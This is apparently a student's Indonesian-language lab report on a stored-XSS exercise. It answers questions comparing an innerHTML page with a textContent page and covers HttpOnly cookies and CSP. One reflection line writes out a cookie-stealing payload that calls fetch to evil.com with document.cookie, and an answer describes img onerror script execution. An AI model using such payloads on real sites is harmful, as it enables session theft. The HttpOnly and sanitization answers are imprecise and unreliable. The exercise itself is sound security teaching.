Eksperimen 1:
Apa yang terjadi? *Komentar dengan script jahat masuk ke database*

Eksperimen 2: 
Kenapa ini bekerja padahal tidak ada tag <script></script>? *Karena scriptnya sudah tersimpan di database, dan korban yang meload halaman dengan comments akan bisa diambil datanya*

Eksperimen 3:
Cookie apa yang muncul di alert? *Yang muncul berisikan data dari cookie*
//Refleksi:  Jika attacker mengganti alert() dengan fetch('https://evil.com?cookie=' + document.cookie), apa yang akan terjadi? *Komentar langsung terkirim tanpa ada alert, dan sepertinya data dari cookie sudah masuk*

Eksperimen 4:
Apa yang berubah di halaman? *Background berubah karena ada comment dengan script jahat yang meminta mengubah warna background*

Eksperimen 5:
Apa yang berbeda? Apakah XSS berhasil? *Yang berbeda adalah codenya, secure tidak menggunakan innerHTML sehingga lebih aman. XSS tidak berhasil, dan scriptnya benar-benar berbentuk comments dan hanya ditampilkan, tidak dijalankan*

Eksperimen 6:
Jelaskan dengan kata-kata sendiri mengapa versi secure tidak vulnerable terhadap XSS. *XSS tidak berhasil di secure karena secure menggunakan textContent, textContent menganggap semua content sebagai teks, bukan HTML.

Pertanyaan refleksi:
1. Mengapa `<img onerror>` bisa menjalankan JavaScript? *Karena, saat imgnya tidak bisa dimuat, maka perintah onerror yang akan jalan, contohnya dengan meminta document.cookie*
2. Apa perbedaan antara Stored XSS dan Reflected XSS dari perspektif attacker? *Kalau stored, tidak membutuhkan orang untuk mengklik linknya, hanya dibutuhkan comment yang bisa menjalankan JavaScript, kalau reflected, attacker harus mengirim link pishingnya ke target, melalui email, wa, atau sms*
3. Mengapa HttpOnly cookie penting dalam konteks XSS? *Karena itu memungkinkan agar web dijalankan hanya melalui request HTTP, tidak bisa melalui JavaScript*
4. Jika kamu perlu menampilkan rich text (dengan formatting), bagaimana caranya agar tetap aman? *Sanitize input, hapus karakter berbahaya seperti (<>, '', dan ""), gunakan juga CSP agar browser langsung memblokir saat ada upaya menggunakan karakter yang berbahaya*
5. Apa kegunaan Content Security Policy (CSP) header? *CSP berguna untuk memberi tahu browser agar menjalankan script dari sumber yang diizinkan*

Deliverables
1.  a. ![alt text](image.png)
    b. ![alt text](image-1.png)
    c. ![alt text](image-2.png)
    d. ![alt text](image-3.png)
2. ![alt text](image-4.png)
3. DI ATAS
4.  Vulnerable: ![alt text](bonus-vulnerable.png)
    Secure: ![alt text](bonus-secure.png)